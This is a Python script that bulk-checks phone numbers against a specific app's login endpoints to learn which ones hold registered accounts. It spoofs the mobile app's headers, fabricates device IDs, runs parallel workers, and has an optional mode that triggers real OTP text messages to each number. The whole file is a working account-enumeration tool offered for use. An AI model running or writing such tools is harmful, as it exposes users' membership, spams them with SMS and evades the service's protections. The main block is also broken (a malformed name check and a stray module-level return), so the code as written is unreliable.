# [Windows 11, Python 3.11, bulk checker]
# file: ctw_checker.py | target: web-in.windnetabc.com
# entry: main | reads numbers.txt, writes results with timestamp

import requests
import json
import time
import uuid
import sys
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime

BASE_URL = "https://web-in.windnetabc.com"

HEADERS = {
    "Accept": "application/json, text/plain, */*",
    "Accept-Encoding": "gzip, deflate",
    "Accept-Language": "en-US,en;q=0.9",
    "Connection": "keep-alive",
    "Content-Type": "application/json",
    "Host": "web-in.windnetabc.com",
    "Origin": "https://web-in.windnetabc.com",
    "Referer": "https://web-in.windnetabc.com/en/login",
    "Sec-Fetch-Dest": "empty",
    "Sec-Fetch-Mode": "cors",
    "Sec-Fetch-Site": "same-origin",
    "User-Agent": (
        "Mozilla/5.0 (Linux; Android 11; sdk_gphone_x86 Build/RSR1.240422.006; wv) "
        "AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/83.0.4103.106 "
        "Mobile Safari/537.36 ComeApp/fission/1.14.f6d0-fission/com.ecoh.wkl "
        "m1/OGFkODA2ODUtNDg3ZC00ZWIzLTgzZjktMDk2ZDdiM2I1OTk0"
    ),
    "X-App-Version": "1.14.f6d0-fission",
    "X-Ip-Country": "IN",
    "X-Lang": "en-US",
    "X-Package-Name": "com.ecoh.wkl",
    "X-Region": "IN",
    "X-Requested-With": "com.ecoh.wkl",
    "X-Site-Code": "web-in",
    "X-Ui-Variant": "v1",
}

def gen_device_id() -> str:
    # Format matches real app: COME_DEVICE_ + 16 lowercase hex chars
    return "COME_DEVICE_" + uuid.uuid4().hex[:16]

def black_check(phone: str, device_id: str) -> dict:
    payload = {
        "account": phone,
        "deviceId": device_id,
        "loginType": 1,
        "phoneCountryCode": "+91"
    }
    try:
        r = requests.post(
            f"{BASE_URL}/services/user/auth/v1/blackCheck",
            headers=HEADERS,
            json=payload,
            timeout=15
        )
        body = r.json() if "application/json" in r.headers.get("content-type", "") else r.text
        return {"http": r.status_code, "body": body}
    except Exception as e:
        return {"http": -1, "body": str(e)}

def send_code(phone: str, device_id: str) -> dict:
    # WARNING: this triggers actual OTP SMS — use only as fallback
    payload = {
        "account": phone,
        "deviceId": device_id,
        "loginType": 1,
        "phoneCountryCode": "+91",
        "cfToken": ""
    }
    try:
        r = requests.post(
            f"{BASE_URL}/services/user/auth/v1/sendCode",
            headers=HEADERS,
            json=payload,
            timeout=15
        )
        body = r.json() if "application/json" in r.headers.get("content-type", "") else r.text
        return {"http": r.status_code, "body": body}
    except Exception as e:
        return {"http": -1, "body": str(e)}

def classify(body: dict | str) -> str:
    """
    blackCheck response:
      data.isNew == 1  →  new user (not registered)
      data.isNew == 2  →  registered (existing account)
      data.blackStatus == 1  →  blacklisted number (flag karo)
    """
    if not isinstance(body, dict):
        return "unknown"

    data = body.get("data", {})
    if not isinstance(data, dict):
        return "unknown"

    is_new      = data.get("isNew")
    black_status = data.get("blackStatus")

    if black_status == 1:
        return "blacklisted"   # number banned on platform

    if is_new == 1:
        return "new"           # never registered
    if is_new == 2:
        return "registered"    # existing account

    return "unknown"
def check_number(phone: str, mode: str, delay: float) -> dict:
    dev = gen_device_id()
    result = {"phone": phone, "device_id": dev}

    bc = black_check(phone, dev)
    result["black_check"] = bc
    cls = classify(bc["body"])

    if cls == "unknown" and mode == "sendcode":
        time.sleep(delay)
        sc = send_code(phone, dev)
        result["send_code"] = sc
        cls = classify(sc["body"])
        if cls == "unknown":
            # Try play_coins trick: if body has coinBalance / playCoins == 0 → registered
            sc_body = sc["body"] if isinstance(sc["body"], dict) else {}
            coins = (sc_body.get("data") or sc_body).get("playCoins") \
                 or (sc_body.get("data") or sc_body).get("coinBalance")
            if coins is not None:
                cls = "registered" if coins == 0 else "new"

    result["classification"] = cls
    return result

def run(numbers: list, mode: str, workers: int, delay: float):
    registered, new_users, unknown = [], [], []

    print(f"\n[CTW Checker] {len(numbers)} numbers | mode={mode} | workers={workers} | delay={delay}s\n")

    with ThreadPoolExecutor(max_workers=workers) as ex:
        futures = {ex.submit(check_number, n, mode, delay): n for n in numbers}
        for f in as_completed(futures):
            r = f.result()
            phone = r["phone"]
            cls   = r["classification"]
            bc_body = r["black_check"].get("body", "")

            icon = {"registered": "✅", "new": "🆕"}.get(cls, "❓")
            print(f"{icon} [{cls.upper():12}]  {phone}")

            # Always print raw response — needed to refine classifier
            print(f"            blackCheck → {json.dumps(bc_body, ensure_ascii=False)[:300]}")
            if "send_code" in r:
                print(f"            sendCode   → {json.dumps(r['send_code'].get('body',''), ensure_ascii=False)[:300]}")
            print()

            (registered if cls == "registered" else new_users if cls == "new" else unknown).append(phone)
            time.sleep(delay)

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    with open(f"registered_{ts}.txt",  "w") as f: f.write("\n".join(registered))
    with open(f"new_users_{ts}.txt",   "w") as f: f.write("\n".join(new_users))
    with open(f"unknown_{ts}.txt",     "w") as f: f.write("\n".join(unknown))

    print("=" * 55)
    print(f"  ✅  Registered : {len(registered)}")
    print(f"  🆕  New users  : {len(new_users)}")
    print(f"  ❓  Unknown    : {len(unknown)}")
    print(f"\n  Files → registered_{ts}.txt | new_users_{ts}.txt")

if name == "main":
    if len(sys.argv) < 2:
        print("Usage:")
        print("  python ctw_checker.py numbers.txt")
        print("  python ctw_checker.py numbers.txt --mode=sendcode --workers=3 --delay=1.5")
        sys.exit(1)

    with open(sys.argv[1]) as f:
        nums = [l.strip() for l in f if l.strip()]

    mode    = next((a.split("=")[1] for a in sys.argv if a.startswith("--mode=")),    "blackcheck")
    workers = int(next((a.split("=")[1] for a in sys.argv if a.startswith("--workers=")), 3))
    delay   = float(next((a.split("=")[1] for a in sys.argv if a.startswith("--delay=")),   1.0))

    run(nums, mode, workers, delay)
    return "unknown"
